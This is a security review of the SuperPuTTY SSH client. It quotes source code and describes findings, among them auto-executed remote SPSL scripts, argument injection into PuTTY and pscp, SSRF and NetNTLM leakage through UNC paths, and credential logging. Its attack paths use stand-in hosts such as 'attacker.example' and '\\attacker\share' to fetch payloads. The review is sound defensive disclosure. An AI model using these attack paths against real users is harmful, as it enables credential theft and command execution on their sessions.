# Security Review: SuperPuTTY

**Repository:** `jimradford/superputty`  
**Commit reviewed:** `db4d0bd` (`Allow manual session sorting, drag & drop`)  
**Review date:** 2026-12-14  
**Scope:** Static, read-only review of the C#/.NET WinForms application (`SuperPutty/`), with emphasis on untrusted session/configuration handling, process execution, scripting, XML parsing, credential handling, host verification, IPC, update logic, and dependencies.

## Executive Summary

The highest-risk issue is that a session definition can point to a remote or local SPSL script that SuperPuTTY downloads and executes automatically when the session is opened, without user approval, integrity checks, or size limits. Session XML is also used to build command lines for PuTTY and pscp and to fetch arbitrary collection URLs/files during loading, creating argument-injection and SSRF/UNC-authentication risks. Credentials are additionally exposed through verbose logging and child-process command lines, and the optional wfreerdp path disables server certificate validation. No hardcoded production secrets, unsafe native memory handling, or known vulnerabilities in the pinned NuGet versions were found.

## Findings

| ID | Severity | Confidence | Finding | CWE |
|---|---|---|---|---|
| H-1 | High | Confirmed | Automatic execution of SPSL scripts referenced by session XML | CWE-829, CWE-494, CWE-918 |
| M-1 | Medium | Confirmed | Argument/option injection into PuTTY and pscp via session fields and remote filenames | CWE-88, CWE-116 |
| M-2 | Medium | Confirmed | Arbitrary URL/file retrieval and unbounded recursion via `CollectionLocation` | CWE-918, CWE-674, CWE-73 |
| M-3 | Medium | Confirmed | Credentials written to logs and exposed on child-process command lines | CWE-532, CWE-214 |
| M-4 | Medium | Confirmed | wfreerdp certificate validation disabled with `/cert-ignore` | CWE-295 |
| L-1 | Low (latent) | Confirmed code, currently unreachable | SSH.NET prototype panel hardcodes a password and has no host-key verification | CWE-295, CWE-798 |
| L-2 | Low | Confirmed endpoint; local exploitability depends on pipe ACLs | Unauthenticated .NET Remoting IPC endpoint opens sessions on request | CWE-306 |
| L-3 | Low | Confirmed; requires settings-file write access | Reflection-based type activation from user/portable settings | CWE-470 |
| L-4 | Low | Confirmed; limited impact | Quote-breaking argument injection into a new SuperPuTTY instance | CWE-88 |
| L-5 | Low | Confirmed; local user action | Unvalidated layout name on rename permits unintended file moves | CWE-22, CWE-73 |

---

### H-1 — Automatic execution of SPSL scripts referenced by session XML

- **Severity:** High
- **Confidence:** Confirmed by code inspection
- **CWE:** CWE-829 (Inclusion of Functionality from Untrusted Control Sphere), CWE-494 (Download of Code Without Integrity Check), CWE-918 (Server-Side Request Forgery)
- **Locations:**
  - `SuperPutty/Data/SessionData.cs:284-295`
  - `SuperPutty/SuperPuTTY.cs:471-509`
  - `SuperPutty/dlgScriptEditor.cs:84-92`
  - `SuperPutty/Scripting/Spsl.cs:88-106`
  - `SuperPutty/Scripting/SendLineCommand.cs:33-38`
  - `SuperPutty/Utils/CommandData.cs:78-101`
  - `SuperPutty/frmSuperPutty.cs:382-394` and `SuperPutty/SuperPuTTY.cs:603-610` (session import)
  - `SuperPutty/ctlPuttyPanel.cs:328-345` (layout restore opens sessions)

**Evidence**

`SessionData` exposes `SPSLFileName` directly from session XML:

```csharp
// SuperPutty/Data/SessionData.cs:284-295
private string m_SPSLFileName = string.Empty;
[XmlAttribute]
[DisplayName("SPSL File")]
[Description("SPSL Script Filename")]
public string SPSLFileName
{
    get { return m_SPSLFileName; }
    set { UpdateField(ref m_SPSLFileName, value, "SPSLFileName"); }
}
```

When a session is opened, `SPSLFileName` is fetched from HTTP(S) or read from the local filesystem/UNC path and passed to the script engine with no prompt or validation:

```csharp
// SuperPutty/SuperPuTTY.cs:471-509
if (!string.IsNullOrWhiteSpace(session.SPSLFileName))
{
    string fileName = session.SPSLFileName;
    string script = string.Empty;

    if(Regex.IsMatch(fileName, @"^https?:\/\/", RegexOptions.IgnoreCase))
    {
        try
        {
            HttpWebRequest req = WebRequest.CreateHttp(fileName);
            var response = req.GetResponse();
            using (var stream = new StreamReader(response.GetResponseStream()))
            {
                script = stream.ReadToEnd();
            }
        }
        catch(Exception)
        {
            script = String.Empty;
        }
    }
    else
    {
        if (fileName.StartsWith("file://", StringComparison.OrdinalIgnoreCase))
        {
            fileName = fileName.Substring("file://".Length);
        }

        if (File.Exists(fileName))
        {
            script = File.ReadAllText(fileName);
        }
    }

    if (!String.IsNullOrEmpty(script))
    {
        ExecuteScriptEventArgs scriptArgs = new ExecuteScriptEventArgs() { Script = script, Handle = panel.AppPanel.AppWindowHandle };
        SPSL.BeginExecuteScript(scriptArgs);
    }
}
```

The script is considered SPSL when it begins with `#!/bin/spsl`, and its commands are executed against the terminal:

```csharp
// SuperPutty/dlgScriptEditor.cs:84-92
public bool IsSPSL {
    get
    {
        if (!string.IsNullOrEmpty(this.Script)
            && this.Script.StartsWith("#!/bin/spsl"))
            return true;
        else
            return false;
    }
}
```

```csharp
// SuperPutty/Scripting/Spsl.cs:88-106
public static void BeginExecuteScript(ExecuteScriptEventArgs scriptArgs)
{
    string[] scriptlines = scriptArgs.Script.Split('\n');
    if (scriptlines.Length > 0
        && scriptArgs.IsSPSL)
    {
        new System.Threading.Thread(delegate ()
        {
            foreach (string line in scriptlines)
            {
                CommandData command;
                TryParseScriptLine(line, out command);
                if (command != null)
                {
                    command.SendToTerminal(scriptArgs.Handle.ToInt32());
                }
            }
        }).Start();
    }
}
```

`SENDLINE` sends arbitrary text plus Enter, and `SendToTerminal` injects each character with `WM_CHAR`:

```csharp
// SuperPutty/Scripting/SendLineCommand.cs:33-38
internal static CommandData SendLineHandler(string arg)
{
    CommandData data = new CommandData(arg, new KeyEventArgs(Keys.Enter), TimeSpan.FromMilliseconds(50));
    return data;
}
```

```csharp
// SuperPutty/Utils/CommandData.cs:78-87
public void SendToTerminal(int handle)
{
    Log.InfoFormat("SendToTerminal: Handle={0}, Command=[{1}]", handle, this);
    if (!string.IsNullOrEmpty(this.Command))
    {
        foreach (Char c in this.Command)
        {
            NativeMethods.SendMessage(handle, NativeMethods.WM_CHAR, (int)c, 0);
        }
    }
```

**Attack path and preconditions**

1. An attacker supplies a malicious `Sessions.XML` (for example via the "Import sessions from file" action) or a layout referencing a session whose `SPSLFileName` is attacker-controlled.
2. The attacker sets `SPSLFileName` to `https://attacker.example/payload.spsl` (or a local/UNC path such as `\\attacker\share\payload.spsl`).
3. When the victim opens the session, restores a layout containing it, or launches it with `-session`, SuperPuTTY downloads/reads the script without confirmation.
4. If the script starts with `#!/bin/spsl`, commands such as `SENDLINE <attacker command>` are typed into the authenticated terminal session and executed by the remote shell. The attacker can also use `PWDPROMPT` to solicit and transmit secrets, `OPENSESSION` to open other configured sessions, or `SLEEP` to stage actions.
5. The UNC path case causes Windows to perform an SMB authentication to the attacker during `File.Exists`/`File.ReadAllText`, potentially leaking the victim's NetNTLM hash. The HTTP(S) case also provides SSRF/tracking and allows a remote server to change the payload at any time; there is no TLS pinning, signature, hash, size cap, or timeout.

**Remediation**

- Treat `SPSLFileName` and imported session XML as untrusted input. Never auto-download or auto-run a script from a session without an explicit, clear user confirmation showing the origin and content.
- Disable HTTP(S) and UNC script sources by default, or enforce a strict allowlist of local directories and approved hosts. If remote scripts are required, require HTTPS, enforce a size cap and timeout, and verify a signature/hash.
- Consider a per-session "trusted script" flag stored outside the importable XML, and require re-approval when the script source or content changes.
- Only execute SPSL after the shebang check and user approval; do not silently execute scripts during layout restore.

---

### M-1 — Argument/option injection into PuTTY and pscp via session fields and remote filenames

- **Severity:** Medium
- **Confidence:** Confirmed by code inspection; exploitation requires a malicious session definition or a malicious/compromised SSH/SFTP server plus a user transfer action
- **CWE:** CWE-88 (Improper Neutralization of Argument Delimiters in a Command), CWE-116 (Improper Encoding or Escaping of Output)
- **Locations:**
  - `SuperPutty/Utils/PuttyStartInfo.cs:94-115,140-152`
  - `SuperPutty/Scp/PscpClient.cs:157-184,234-273,314-322,625-671`
  - `SuperPutty/PscpTransfer.cs:414-425,456-469`
  - `SuperPutty/Utils/CygtermStartInfo.cs:35-44`
  - `SuperPutty/Utils/RDPStartinfo.cs:45-54`
  - `SuperPutty/Utils/VNCStartinfo.cs:48-54`
  - `SuperPutty/Utils/ExternalApplications.cs:27-31,53-56`

**Evidence**

PuTTY arguments are built by string concatenation. `PuttySession` is wrapped in quotes, but `Username`, `Host`, and `ExtraArgs` are not escaped:

```csharp
// SuperPutty/Utils/PuttyStartInfo.cs:99-112
string args = "-" + session.Proto.ToString().ToLower() + " ";
args += !String.IsNullOrEmpty(session.Password) && session.Password.Length > 0 && SuperPuTTY.Settings.AllowPlainTextPuttyPasswordArg
    ? "-pw " + (includePassword ? session.Password : "XXXXX") + " "
    : "";
args += "-P " + session.Port + " ";
args += !String.IsNullOrEmpty(session.PuttySession) ? "-load \"" + session.PuttySession + "\" " : "";

args += !String.IsNullOrEmpty(SuperPuTTY.Settings.PuttyDefaultParameters) ? SuperPuTTY.Settings.PuttyDefaultParameters + " " : "";

//If extra args contains the password, delete it (it's in session.password)
string extraArgs = CommandLineOptions.replacePassword(session.ExtraArgs,"");
args += !String.IsNullOrEmpty(extraArgs) ? extraArgs + " " : "";
args += !String.IsNullOrEmpty(session.Username) && session.Username.Length > 0 ? " -l " + session.Username + " " : "";
args += session.Host;
```

The resulting string is passed directly as the process `Arguments`:

```csharp
// SuperPutty/Utils/PuttyStartInfo.cs:140-151
public void StartStandalone()
{
    ProcessStartInfo startInfo = new ProcessStartInfo
    {
        FileName = this.Executable,
        Arguments = this.Args
    };
    ...
    Process.Start(startInfo);
}
```

The pscp code has the same pattern. Remote file names are parsed from the server's directory listing and then wrapped with quotes, but embedded quotes are not escaped or rejected:

```csharp
// SuperPutty/Scp/PscpClient.cs:625,639-647
Regex regExFileLine = new Regex(@"^(?<Permissions>[cdrwx\-lSst]+)\s+(?<LinkCount>\d+)\s+(?<OwnerName>\w+|\w+\.\w+\w+|\w+\.\w+|\w+\-\w+)\s+(?<GroupName>\w+|\w+\.\w+\w+|\w+\.\w+|\w+\-\w+)\s+(?<BlockCount>\d+)\s+(?<Timestamp>(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec).{9})\s{1}(?<FileName>.*)$");
...
string name = match.Groups["FileName"].Value;
fileInfo = new BrowserFileInfo
{
    Name = name,
    Path = name,
    ...
};
```

```csharp
// SuperPutty/Scp/PscpClient.cs:253-270
if (target.Source == SourceType.Remote)
{
    foreach(BrowserFileInfo file in source)
    {
        sb.AppendFormat("\"{0}\" ", file.Path);
    }
    sb.AppendFormat(" {0}@{1}:\"{2}\"", session.Username, session.Host, target.Path);
}
else
{
    ...
    sb.AppendFormat(" {0}@{1}:\"{2}\" ", session.Username, session.Host, source[0].Path);
    sb.AppendFormat("\"{0}\"", target.Path);
}
```

The legacy `PscpTransfer` upload path similarly builds a command line with quoted `PuttySession` and local source but unquoted `Host`, `Username`, and target:

```csharp
// SuperPutty/PscpTransfer.cs:456-469
string args = "-r -agent ";
args += !String.IsNullOrEmpty(m_Session.PuttySession)
    ? "-load \"" + m_Session.PuttySession + "\" "
    : "";
args += !String.IsNullOrEmpty(m_Session.Password) && m_Session.Password.Length > 0
    ? "-pw " + m_Session.Password + " "
    : "";
args += "-P " + m_Session.Port + " ";
args += "\"" + files[0] + "\" ";
args += !String.IsNullOrEmpty(m_Session.Username) ? m_Session.Username + "@" : "";
args += m_Session.Host + ":" + target;
...
processCopyToRemote.StartInfo.Arguments = args;
```

Other protocol launchers also concatenate session fields, e.g. VNC password/host and wfreerdp host/extra arguments (`VNCStartinfo.cs:48-54`, `RDPStartinfo.cs:45-54`), and FileZilla/WinSCP URI parameters are built from unescaped `Host`, `RemotePath`, and `LocalPath` (`ExternalApplications.cs:27-31,53-56`).

**Attack path and preconditions**

- **Malicious session XML:** An imported session can set `Host` to a value containing spaces and additional PuTTY options (for example `-load ...` or `-i ...`) or set `Username` to a value that closes the intended argument boundary. When the victim opens the session, PuTTY or pscp receives attacker-chosen options.
- **Malicious SFTP server:** A compromised or attacker-controlled server can return a directory entry whose filename contains `"` and additional pscp options. When the user browses the directory and initiates a download/copy, `ToArgs` produces a pscp command line with attacker-controlled option tokens. Because pscp is invoked directly (`UseShellExecute = false` at `PscpClient.cs:445-454`), this is argument injection rather than OS-shell execution, but it can alter transfer options, source/destination arguments, saved-session loading, or file handling.
- The `ExternalApplications` URI builders similarly allow session fields such as `LocalPath` or `Host` to break out of the intended `sftp://` URL or quoted `-rawsettings` value, potentially adding FileZilla/WinSCP command-line arguments if the user opens the external client.

**Remediation**

- Stop building process arguments as strings. Use a structured argument API or a single, central Windows command-line quoting function that correctly escapes quotes/backslashes for every untrusted value; validate and reject control characters and newlines.
- Pass PuTTY/pscp options before positional arguments explicitly and ensure user-controlled hostnames/usernames/paths cannot begin with `-` or inject option tokens.
- Reject remote filenames containing `"`, NUL, CR/LF, or unexpected path separators when parsing `ScpLineParser`; use the protocol API rather than parsing text listings where possible.
- Add unit tests for quote/space/dash/backslash payloads in every launcher (`PuttyStartInfo`, `PscpClient`, `PscpTransfer`, `VNCStartinfo`, `RDPStartinfo`, `CygtermStartInfo`, `ExternalApplications`).

---

### M-2 — Arbitrary URL/file retrieval and unbounded recursion via `CollectionLocation`

- **Severity:** Medium
- **Confidence:** Confirmed by code inspection
- **CWE:** CWE-918 (Server-Side Request Forgery), CWE-674 (Uncontrolled Recursion), CWE-73 (External Control of File Name or Path)
- **Locations:**
  - `SuperPutty/Data/SessionData.cs:419-457,480-511`
  - `SuperPutty/SuperPuTTY.cs:287-296,603-610`

**Evidence**

`LoadSessionsFromFile` treats `CollectionLocation` as either an HTTP(S) URL or a local path, fetches it without an allowlist or user confirmation, and recursively calls itself for nested collections:

```csharp
// SuperPutty/Data/SessionData.cs:419-435
public static List<SessionData> LoadSessionsFromFile(string location)
{
    List<SessionData> sessions = new List<SessionData>();

    WorkaroundCygwinBug();
    XmlSerializer s = new XmlSerializer(sessions.GetType());

    if (Regex.IsMatch(location, @"^https?:\/\/", RegexOptions.IgnoreCase))
    {
        try
        {
            var uri = new Uri(location);
            HttpWebRequest req = WebRequest.CreateHttp(uri);
            var response = req.GetResponse();
            using (StreamReader r = new StreamReader(response.GetResponseStream()))
            {
                sessions = (List<SessionData>)s.Deserialize(r);
            }
```

```csharp
// SuperPutty/Data/SessionData.cs:479-492
//If there are any collections specified, then load those in now
for(var i = 0; i < sessions.Count; i++)
{
    if(!string.IsNullOrEmpty(sessions[i].CollectionLocation))
    {
        var collectionLocation = sessions[i].CollectionLocation;
        ...
        var sessionsToAdd = LoadSessionsFromFile(collectionLocation);
```

`LoadSessionsFromFile` is called during normal startup (`SuperPuTTY.cs:294-296`) and during file import (`SuperPuTTY.cs:603-610`).

**Attack path and preconditions**

- A malicious `Sessions.XML` (imported or loaded from a shared settings folder) contains a session with `CollectionLocation="http://attacker.example/..."` or `CollectionLocation="\\attacker\share\payload.xml"`.
- On application startup or session import, SuperPuTTY performs the HTTP(S) request or opens the UNC path without asking the user. This can be used for SSRF against internal services, to track when a user opens the app, or to trigger SMB authentication to an attacker host and leak NetNTLM credentials.
- Because collection loading is recursive and has no cycle detection, depth limit, size limit, or timeout, a collection that references itself or a chain of attacker-controlled endpoints can exhaust stack/memory or hang the application (denial of service).
- There is also a logic error at `SessionData.cs:447-450`: for HTTP-loaded sessions, the code assigns the resolved `CollectionLocation` value to `session.SPSLFileName` instead of `session.CollectionLocation`, leaving the collection location unrewritten. This can cause unexpected script loading and incorrect relative-path behavior.

**Remediation**

- Disable automatic collection fetching by default, or require explicit user approval for each collection location and restrict it to an allowlist of trusted hosts/directories.
- Reject UNC paths and non-HTTP(S) schemes unless explicitly approved; block loopback/link-local/metadata IP ranges if remote collections remain supported.
- Add a recursion depth/visited-URI cap, response size limit, and timeout. Fix the `CollectionLocation`/`SPSLFileName` assignment bug at `SessionData.cs:449`.

---

### M-3 — Credentials written to logs and exposed on child-process command lines

- **Severity:** Medium
- **Confidence:** Confirmed by code inspection
- **CWE:** CWE-532 (Insertion of Sensitive Information into Log File), CWE-214 (Invocation of Process Using Visible Sensitive Information)
- **Locations:**
  - `SuperPutty/Utils/CommandLineOptions.cs:67-69`
  - `SuperPutty/Utils/SingleInstanceHelper.cs:62-64`
  - `SuperPutty/Utils/CommandData.cs:78-80`
  - `SuperPutty/Properties/Settings.cs:42-45`
  - `SuperPutty/PscpTransfer.cs:456-469`
  - `SuperPutty/Scp/PscpClient.cs:157-184,234-246`
  - `SuperPutty/Utils/PuttyStartInfo.cs:99-102`
  - `SuperPutty/Utils/VNCStartinfo.cs:48-49`
  - `SuperPutty/Utils/ExternalApplications.cs:24-31,44-56`
  - `SuperPutty/App.config:36-46,65-69`

**Evidence**

The full command-line argument array is logged, including `-pw <password>`:

```csharp
// SuperPutty/Utils/CommandLineOptions.cs:67-69
void Parse(string[] args)
{
    Log.InfoFormat("CommandLine: [{0}]", String.Join(" ", args));
```

The single-instance receiver and every terminal command sent by the command bar or SPSL are also logged. `PWDPROMPT` returns a password as a `CommandData`, which is then logged by `SendToTerminal`:

```csharp
// SuperPutty/Utils/SingleInstanceHelper.cs:62-64
public void Run(String[] args)
{
    Log.InfoFormat("Received remote Run command: [{0}]", String.Join(" ", args));
```

```csharp
// SuperPutty/Utils/CommandData.cs:78-80
public void SendToTerminal(int handle)
{
    Log.InfoFormat("SendToTerminal: Handle={0}, Command=[{1}]", handle, this);
```

```csharp
// SuperPutty/Properties/Settings.cs:42-45
private void SettingChangingEventHandler(object sender, System.Configuration.SettingChangingEventArgs e) {
    // Add code to handle the SettingChangingEvent event here.
    Log.DebugFormat("SettingChanging: name={0}, oldVal={1}, newVal={2}", e.SettingName, this[e.SettingName], e.NewValue);
}
```

The log configuration uses DEBUG as the root level and writes to `${TEMP}/SuperPuTTY.log`:

```xml
<!-- SuperPutty/App.config:36-46,65-69 -->
<appender name="RollingFileAppender" type="log4net.Appender.RollingFileAppender">
  <file value="${TEMP}/SuperPuTTY.log"/>
  ...
</appender>
...
<root>
  <level value="DEBUG"/>
  <appender-ref ref="ConsoleAppender"/>
  <appender-ref ref="RollingFileAppender"/>
</root>
```

The pscp upload path logs the full argument string, including the plaintext `-pw` value:

```csharp
// SuperPutty/PscpTransfer.cs:461-468
args += !String.IsNullOrEmpty(m_Session.Password) && m_Session.Password.Length > 0
    ? "-pw " + m_Session.Password + " "
    : "";
...
Logger.Log("Args: '{0} {1}'", processCopyToRemote.StartInfo.FileName, args);
```

In addition, the pscp copy path always appends `-pw` whenever a password exists, bypassing the `AllowPlainTextPuttyPasswordArg` setting that is checked elsewhere:

```csharp
// SuperPutty/Scp/PscpClient.cs:243-246
if (!String.IsNullOrEmpty(password))
{
    sb.Append("-pw ").Append(password).Append(" ");
}
```

VNC likewise always puts the password on the process command line:

```csharp
// SuperPutty/Utils/VNCStartinfo.cs:48-49
if (!String.IsNullOrEmpty(session.Password))
    this.Args += "-password=\"" + session.Password + "\" ";
```

**Attack path and preconditions**

- A user launches SuperPuTTY with `-pw secret`, uses the command bar for a password/secret, uses SPSL `PWDPROMPT`, or performs a pscp upload. The secret is written to `%TEMP%\SuperPuTTY.log` and remains there across runs (append mode, up to 10 MB per file plus backups).
- Any process or user able to read the log file or inspect process command lines (for example EDR/telemetry tools, another process at the same integrity level, or a support bundle that includes `%TEMP%`) can recover credentials.
- Even when the user has disabled `AllowPlainTextPuttyPasswordArg`, pscp transfers and VNC still place passwords on command lines, so the setting does not consistently enforce its security intent.

**Remediation**

- Never log raw argv/command strings. Redact `-pw`, `-password`, `-pwfile`, URI userinfo, and any password-bearing settings before logging.
- Remove or lower the log level to `INFO`/`WARN` for release builds; do not log terminal command contents or `PWDPROMPT` results.
- Remove password arguments from pscp/PuTTY/VNC command lines. Prefer Pageant/agent or stdin-based authentication; if a temporary password file is unavoidable, use a restricted-ACL temporary file and delete it immediately.
- Enforce `AllowPlainTextPuttyPasswordArg` consistently or remove the option entirely.

---

### M-4 — wfreerdp certificate validation disabled with `/cert-ignore`

- **Severity:** Medium
- **Confidence:** Confirmed by code inspection; requires wfreerdp configured and a network attacker/MITM position
- **CWE:** CWE-295 (Improper Certificate Validation)
- **Location:** `SuperPutty/Utils/RDPStartinfo.cs:43-54`

**Evidence**

```csharp
// SuperPutty/Utils/RDPStartinfo.cs:43-54
if (binName.EndsWith("\\wfreerdp.exe"))
{
    this.Args = "/cert-ignore /size:1920x1080 +window-drag /disp /workarea /network:wan +auto-reconnect /auto-reconnect-max-retries:0 +bitmap-cache /v:" + session.Host;

    if (session.Port != 0)
        this.Args += ":" + session.Port.ToString() + " ";

    if (session.Username != "")
        this.Args += "/u:"+session.Username;

    if (!String.IsNullOrEmpty(session.ExtraArgs))
        this.Args += session.ExtraArgs + " ";
}
```

**Attack path and preconditions**

- The user configures `RDPExe` to point to `wfreerdp.exe` and opens an RDP session.
- An attacker on the network path can present an arbitrary RDP server certificate. Because `/cert-ignore` disables validation, wfreerdp proceeds and the attacker can intercept credentials/session data or relay the connection.

**Remediation**

- Remove `/cert-ignore`. Use wfreerdp's normal certificate validation and, where needed, configure a trusted certificate or explicit certificate fingerprint (`/cert:name`, `/cert-type`, or the appropriate wfreerdp pinning option).
- Warn users if they manually add `/cert-ignore` through `ExtraArgs`, and document the risk.

---

### L-1 — SSH.NET prototype panel hardcodes a password and has no host-key verification

- **Severity:** Low (latent; the panel is currently not wired into normal session opening)
- **Confidence:** Confirmed code; impact theoretical while unreferenced
- **CWE:** CWE-295 (Improper Certificate Validation), CWE-798 (Use of Hard-coded Credentials)
- **Location:** `SuperPutty/ctlSshNetPanel.cs:42-57`

**Evidence**

```csharp
// SuperPutty/ctlSshNetPanel.cs:42-57
private void CreatePanel()
{
    Session.Password = "something";
    Renci.SshNet.SshClient sshClient = new SshClient(Session.Host, Session.Username, Session.Password);
    try
    {
        sshClient.Connect();
    }
    catch (Exception ex)
    {
        Console.WriteLine(ex);
    }
    var shell = sshClient.CreateShellStream("Test", 80, 50, 800, 600, 1024);
    shell.DataReceived += Shell_DataReceived;

    shell.WriteAsync(Encoding.UTF8.GetBytes("ls"), 0, 2);
}
```

**Analysis**

- The password is unconditionally overwritten with the literal `"something"`, so real session credentials are ignored and the connection will fail unless that is genuinely the password.
- No `HostKeyReceived` handler or host-key fingerprint check is registered before `Connect()`. SSH.NET accepts the server key by default unless the caller validates `HostKeyReceived`, so enabling this panel would expose users to MITM attacks.
- A repository-wide search found no instantiation of `ctlSshNetPanel`; `ConnectionProtocol.SSHNet` exists in the enum and edit dialog, but `OpenProtoSession` still launches PuTTY via `PuttyStartInfo`. The issue is therefore latent rather than currently exploitable through the UI.

**Remediation**

- Remove the unused prototype panel, or implement it properly: do not hardcode a password; use the session credential or agent/key authentication; subscribe to `HostKeyReceived`, compare against a trusted known-hosts store/fingerprint, and abort on mismatch.
- Wire the protocol consistently only after host-key verification is in place.

---

### L-2 — Unauthenticated .NET Remoting IPC endpoint opens sessions on request

- **Severity:** Low
- **Confidence:** Confirmed endpoint; local exploitability depends on OS named-pipe ACLs and single-instance mode being enabled
- **CWE:** CWE-306 (Missing Authentication for Critical Function)
- **Locations:**
  - `SuperPutty/Utils/SingleInstanceHelper.cs:18-33,35-68`
  - `SuperPutty/Program.cs:63-67`

**Evidence**

```csharp
// SuperPutty/Utils/SingleInstanceHelper.cs:22-25
IpcChannel ipcCh = new IpcChannel(ChannelName);
ChannelServices.RegisterChannel(ipcCh, false);
RemotingConfiguration.RegisterWellKnownServiceType(
    typeof(SingleInstanceHelper), SingleInstanceServiceName, WellKnownObjectMode.SingleCall);
```

```csharp
// SuperPutty/Utils/SingleInstanceHelper.cs:62-68
public void Run(String[] args)
{
    Log.InfoFormat("Received remote Run command: [{0}]", String.Join(" ", args));
    CommandLineOptions cmd = new CommandLineOptions(args);
    SessionDataStartInfo ssi = cmd.ToSessionStartInfo();
    SuperPuTTY.OpenSession(ssi);
}
```

**Attack path and preconditions**

- When `SingleInstanceMode`/`SuperPuTTY.SingleInstance` is enabled, the application registers an IPC remoting service named `SuperPuTTY/SingleInstance` with the security flag set to `false`.
- A local process able to connect to the IPC channel can invoke `Run(string[])` with arbitrary command-line arguments. With `-session <id>`, this opens an existing session, which also triggers H-1 (automatic SPSL execution) if that session has an SPSL script. With ad-hoc arguments, it can cause SuperPuTTY to open attacker-chosen sessions/hosts.
- The endpoint does not authenticate or authorize the caller, and the remoting call is logged with the full argument list (see M-3). Actual cross-user reachability is mediated by the underlying named-pipe ACL, so this is not assumed to be remotely reachable.

**Remediation**

- Replace .NET Remoting with a local named pipe or window message that applies a current-user-only ACL and validates the caller.
- Remove or restrict the remote `Run` surface; if retained, pass only a validated, already-parsed command object and never accept arbitrary command lines.
- Do not log the raw argument list.

---

### L-3 — Reflection-based type activation from user/portable settings

- **Severity:** Low
- **Confidence:** Confirmed code; requires write access to the settings file or an attacker-supplied portable settings file
- **CWE:** CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Locations:**
  - `SuperPutty/ctlApplicationPanel.cs:94-95`
  - `SuperPutty/Utils/TabSwitcher.cs:49-58`
  - `SuperPutty/Utils/PortableSettingsProvider.cs:77-110,157-163`

**Evidence**

```csharp
// SuperPutty/ctlApplicationPanel.cs:94-95
string typeName = string.IsNullOrEmpty(SuperPuTTY.Settings.WindowActivator) ? ActivatorTypeName : SuperPuTTY.Settings.WindowActivator;
this.m_windowActivator = (WindowActivator)Activator.CreateInstance(Type.GetType(typeName));
```

```csharp
// SuperPutty/Utils/TabSwitcher.cs:49-58
public static ITabSwitchStrategy StrategyFromTypeName(String typeName)
{
    ITabSwitchStrategy strategy = Strategies[0];
    try
    {
        Type t = Type.GetType(typeName);
        if (t != null)
        {
            strategy = (ITabSwitchStrategy)Activator.CreateInstance(t);
        }
    }
```

The `WindowActivator` and `TabSwitcher` values come from the portable settings XML, which is loaded from `%USERPROFILE%\SuperPutty.settings` or the application directory:

```csharp
// SuperPutty/Utils/PortableSettingsProvider.cs:77-83,99-108,157-163
paths[0] = Environment.GetEnvironmentVariable("USERPROFILE");
paths[1] = Path.GetDirectoryName(Application.ExecutablePath);
...
XmlDocument settingsXML = new XmlDocument();
string settingsFile = GetAppSettingsFilePath();
this.SettingsXML.Load(settingsFile);
```

**Analysis**

- If an attacker can modify the user's settings file (for example a shared/portable installation directory or a profile-sync/backup compromise), they can set `WindowActivator` to an arbitrary assembly-qualified type name. `Type.GetType` loads the type and `Activator.CreateInstance` runs its public parameterless constructor before the cast. Legitimate in-app choices are restricted by the settings UI, but the settings file itself is trusted without validation.
- The same trust assumption applies to configured executable paths (`PuttyExe`, `PscpExe`, etc.); an attacker with settings-file write access can likely achieve code execution directly, so this is primarily a defense-in-depth issue.

**Remediation**

- Use an explicit allowlist mapping setting values to known strategy/activator types rather than `Type.GetType` on arbitrary strings.
- Validate that the loaded settings file is in a user-only location with appropriate ACLs, and avoid loading portable settings from a shared application directory unless explicitly enabled.
- Validate configured executable paths against expected names/directories or warn on changes.

---

### L-4 — Quote-breaking argument injection into a new SuperPuTTY instance

- **Severity:** Low
- **Confidence:** Confirmed by code inspection; impact limited to the new SuperPuTTY process
- **CWE:** CWE-88 (Improper Neutralization of Argument Delimiters in a Command)
- **Location:** `SuperPutty/SuperPuTTY.cs:250-260`

**Evidence**

```csharp
// SuperPutty/SuperPuTTY.cs:250-260
public static void LoadLayoutInNewInstance(LayoutData layout)
{
    ReportStatus($"Starting new instance with layout, {layout.Name}");
    Process.Start(Assembly.GetExecutingAssembly().Location, "-layout \"" + layout.Name + "\"");
}

public static void LoadSessionInNewInstance(string sessionId)
{
    ReportStatus($"Starting session in new instance, {sessionId}");
    Process.Start(Assembly.GetExecutingAssembly().Location, "-session \"" + sessionId + "\"");
}
```

**Analysis**

- `layout.Name` is derived from a layout filename (`LayoutData.cs:11-15`), and `sessionId` comes from session configuration. A value containing `"` can terminate the quoted argument and add additional SuperPuTTY CLI arguments (for example `-pw`, `-load`, or an unflagged host argument).
- The target is another instance of SuperPuTTY rather than an OS shell, so this is not direct arbitrary command execution. However, it can cause the new instance to open attacker-chosen sessions or reinterpret CLI options if a malicious session/layout name is imported and the user invokes "load in new instance".

**Remediation**

- Apply the same centralized argument-quoting helper used for external processes, and reject quotes/control characters in layout names and session IDs.
- Prefer passing the layout/session identifier via a structured IPC mechanism rather than reconstructing a command line.

---

### L-5 — Unvalidated layout name on rename allows unintended file moves

- **Severity:** Low
- **Confidence:** Confirmed by code inspection; requires the local user to enter a crafted name
- **CWE:** CWE-22 (Improper Limitation of a Pathname to a Restricted Directory), CWE-73 (External Control of File Name or Path)
- **Locations:**
  - `SuperPutty/LayoutsList.cs:112-142`
  - `SuperPutty/SuperPuTTY.cs:156-170`

**Evidence**

The rename dialog's validator only rejects duplicate names and does not reject path separators or `..`:

```csharp
// SuperPutty/LayoutsList.cs:131-142
bool ValidateLayoutName(string name, out string error)
{
    LayoutData layout = SuperPuTTY.FindLayout(name);
    if (layout != null)
    {
        error = "Layout exists with same name";
        return false;
    }
    error = null;
    return true;
}
```

`RenameLayout` then combines the unvalidated name with the layout directory and calls `File.Move`:

```csharp
// SuperPutty/SuperPuTTY.cs:165-169
string fileOld = layout.FilePath;
string fileNew = Path.Combine(Path.GetDirectoryName(layout.FilePath), newName) + ".xml";
File.Move(fileOld, fileNew);
layout.Name = newName;
layout.FilePath = fileNew;
```

**Analysis**

Because the input comes from the local rename dialog rather than an imported file, this is not a remote attack path. A user-supplied name containing `..\` or a subdirectory can move the layout file outside the expected layout directory or make the operation fail. The filename itself is derived safely from `Path.GetFileNameWithoutExtension` at `LayoutData.cs:11-15`, so imported layout filenames cannot trigger this without a user rename action.

**Remediation**

- Reject path separator characters, `..`, leading/trailing dots/spaces, and reserved Windows device names in `ValidateLayoutName`, and require a non-empty basename.
- Recompute the destination with `Path.GetFileName(newName)` and verify the resolved path stays within the layout directory.

---

## Dependency and Version Notes

| Component | Version / target | Notes |
|---|---|---|
